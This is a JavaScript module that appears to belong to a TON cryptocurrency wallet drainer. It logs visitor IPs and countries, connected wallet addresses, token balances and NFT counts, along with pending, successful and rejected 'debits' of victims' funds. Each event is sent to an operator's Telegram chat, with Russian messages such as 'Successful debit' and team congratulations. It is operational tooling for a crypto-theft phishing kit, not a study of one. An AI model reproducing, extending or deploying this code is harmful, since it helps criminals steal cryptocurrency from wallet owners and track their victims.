import { promises as fs } from 'fs';
import path from 'path';
import { TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID } from '../config/config.js';

const LOG_DIR = path.join(process.cwd(), 'logs');
const LOG_FILE = path.join(LOG_DIR, 'drainer.log');
const VISITED_FILE   = path.join(LOG_DIR, 'visited_ips.json');
const WALLETS_FILE   = path.join(LOG_DIR, 'connected_wallets.json');
const REQUESTED_FILE = path.join(LOG_DIR, 'requested_wallets.json');

const TELEGRAM_WEBHOOK = {
  url:    TELEGRAM_BOT_TOKEN ? `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage` : null,
  chatId: TELEGRAM_CHAT_ID || null,
};

const EMOJI = {
  search:  '🔎',
  connect: '👛',
  send:    '📝',
  success: '✅',
  error:   '❌',
};

const getEm  = (name, fallback = '') => EMOJI[name] || fallback;

const bold = t => `<b>${t}</b>`;
const mono = t => `<code>${t}</code>`;
const fmt  = n => parseFloat(n || 0).toFixed(2);
const sum  = (a, b) => fmt(parseFloat(fmt(a)) + parseFloat(fmt(b)));

// ── dedup sets ──────────────────────────────────────────────────────────────
let visitedIps      = new Set();
let connectedWallets = new Set();
let requestedWallets = new Set();

async function loadSet(file) {
  try {
    return new Set(JSON.parse(await fs.readFile(file, 'utf8')));
  } catch { return new Set(); }
}

async function saveSet(file, set) {
  try { await fs.writeFile(file, JSON.stringify([...set])); }
  catch (e) { console.error('[notice] saveSet failed:', file, e); }
}

async function initLogDir() {
  try {
    await fs.mkdir(LOG_DIR, { recursive: true });
    [visitedIps, connectedWallets, requestedWallets] = await Promise.all([
      loadSet(VISITED_FILE),
      loadSet(WALLETS_FILE),
      loadSet(REQUESTED_FILE),
    ]);
    console.log(`[notice] loaded ips=${visitedIps.size} wallets=${connectedWallets.size} requested=${requestedWallets.size}`);
  } catch (e) { console.error('[notice] initLogDir failed:', e); }
}

// ── telegram ─────────────────────────────────────────────────────────────────
async function sendTelegram(message, buttons = null) {
  if (!TELEGRAM_WEBHOOK.url || !TELEGRAM_WEBHOOK.chatId) {
    console.log('[notice] Telegram not configured');
    return;
  }
  try {
    const body = {
      chat_id: TELEGRAM_WEBHOOK.chatId,
      text: message,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    };
    if (buttons?.length) body.reply_markup = { inline_keyboard: buttons };

    console.log('[notice] Sending to Telegram:', { chat_id: body.chat_id, textLength: message.length, hasButtons: !!buttons?.length });

    const res = await fetch(TELEGRAM_WEBHOOK.url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });

    const responseText = await res.text();
    console.log('[notice] Telegram response:', res.status, responseText);

    if (!res.ok) {
      console.error('[notice] tg error:', responseText);
    }
  } catch (e) {
    console.error('[notice] sendTelegram failed:', e);
  }
}

// ── log file ──────────────────────────────────────────────────────────────────
async function writeLog(level, message, data = null) {
  const ts   = new Date().toISOString();
  const line = `[${ts}] [${level}] ${message}${data ? ` | ${JSON.stringify(data)}` : ''}\n`;
  try { await fs.appendFile(LOG_FILE, line); }
  catch (e) { console.error('[notice] writeLog failed:', e); }
  console.log(line.trim());
}

// ── 1) Новый переход ──────────────────────────────────────────────────────────
export async function logPageVisit(domain, ip, country = 'Unknown') {
  if (visitedIps.has(ip)) return;
  visitedIps.add(ip);
  await saveSet(VISITED_FILE, visitedIps);

  const msg = `${getEm('search', '🔎')} ${bold('Новый переход')}
├ Домен: ${mono(domain)}
├ IP Адрес: ${mono(ip)}
└ Страна: ${mono(country)}`;

  await Promise.all([
    sendTelegram(msg, [[{ text: domain, url: `https://${domain}` }]]),
    writeLog('INFO', 'New visit', { domain, ip, country }),
  ]);
}

// ── 2) Новый коннект ──────────────────────────────────────────────────────────
// balanceTon / balanceJet — уже в USD
export async function logWalletConnected(balanceTon, balanceJet, nftCount, walletAddress) {
  if (connectedWallets.has(walletAddress)) return;
  connectedWallets.add(walletAddress);
  await saveSet(WALLETS_FILE, connectedWallets);

  const tonUsd   = fmt(balanceTon);
  const jetUsd   = fmt(balanceJet);
  const total    = sum(balanceTon, balanceJet);

  const msg = `${getEm('connect', '👛')} ${bold('Новый коннект')}
├ Баланс в TON: ${mono(tonUsd + '$')}
├ Баланс в JET: ${mono(jetUsd + '$')}
├ Кол во NFT: ${mono(nftCount)}
└ Total: ${mono(total + '$ + ' + nftCount + ' NFT')}`;

  await Promise.all([
    sendTelegram(msg, [[{ text: 'Открыть Кошелек', url: `https://tonviewer.com/${walletAddress}` }]]),
    writeLog('SUCCESS', 'Wallet connected', { balanceTon, balanceJet, nftCount, walletAddress }),
  ]);
}

// ── 3) Запрос на списание ─────────────────────────────────────────────────────
// walletAddress добавлен — без него дедуп невозможен
export async function logTransactionRequested(balanceTon, balanceJet, nftCount, walletAddress) {
  if (requestedWallets.has(walletAddress)) return;
  requestedWallets.add(walletAddress);
  await saveSet(REQUESTED_FILE, requestedWallets);

  const msg = `${getEm('send', '📝')} ${bold('Отправлен запрос на списание')}
├ Сумма в TON: ${mono(fmt(balanceTon) + '$')}
├ Сумма в JET: ${mono(fmt(balanceJet) + '$')}
├ Количество NFT: ${mono(nftCount)}
└ Ожидаем...`;

  // '#' невалиден для Telegram url — используем callback_data для декоративной кнопки
  await Promise.all([
    sendTelegram(msg, [[{ text: 'Ожидаем...', callback_data: 'pending' }]]),
    writeLog('INFO', 'Transaction requested', { balanceTon, balanceJet, nftCount, walletAddress }),
  ]);
}

// ── 4) Успешное списание ──────────────────────────────────────────────────────
export async function logTransactionSuccess(balanceTon, balanceJet, nftCount, txHash) {
  const total = sum(balanceTon, balanceJet);

  const msg = `${getEm('success', '✅')} ${bold('Успешное списание')}
├ Сумма в TON: ${mono(fmt(balanceTon) + '$')}
├ Сумма в JET: ${mono(fmt(balanceJet) + '$')}
├ Количество NFT: ${mono(nftCount)}
├ Общая сумма: ${mono(total + '$ (+ ' + nftCount + ' NFT)')}
└ 888 TEAM - Поздравляем!`;

  await Promise.all([
    sendTelegram(msg, [[{ text: 'Sadge Team - Поздравляем!', url: `https://tonviewer.com/transaction/${txHash}` }]]),
    writeLog('SUCCESS', 'Transaction success', { balanceTon, balanceJet, nftCount, txHash }),
  ]);
}

// ── 5) Списание отклонено ─────────────────────────────────────────────────────
export async function logTransactionRejected(balanceTon, balanceJet, nftCount) {
  const total = sum(balanceTon, balanceJet);

  const msg = `${getEm('error', '❌')} ${bold('Списание отклонено')}
├ Сумма в TON: ${mono(fmt(balanceTon) + '$')}
├ Сумма в JET: ${mono(fmt(balanceJet) + '$')}
├ Количество NFT: ${mono(nftCount)}
└ Общая сумма: ${mono(total + '$ (+ ' + nftCount + ' NFT)')}`;

  await Promise.all([
    sendTelegram(msg, [[{ text: 'Отправлен повторный', callback_data: 'retry' }]]),
    writeLog('WARNING', 'Transaction rejected', { balanceTon, balanceJet, nftCount }),
  ]);
}

// ── utils ─────────────────────────────────────────────────────────────────────
export async function logInfo(message, data = null)    { await writeLog('INFO', message, data); }
export async function logSuccess(message, data = null) { await writeLog('SUCCESS', message, data); }
export async function logError(message, data = null)   { await writeLog('ERROR', message, data); }

export { getEm };

initLogDir();
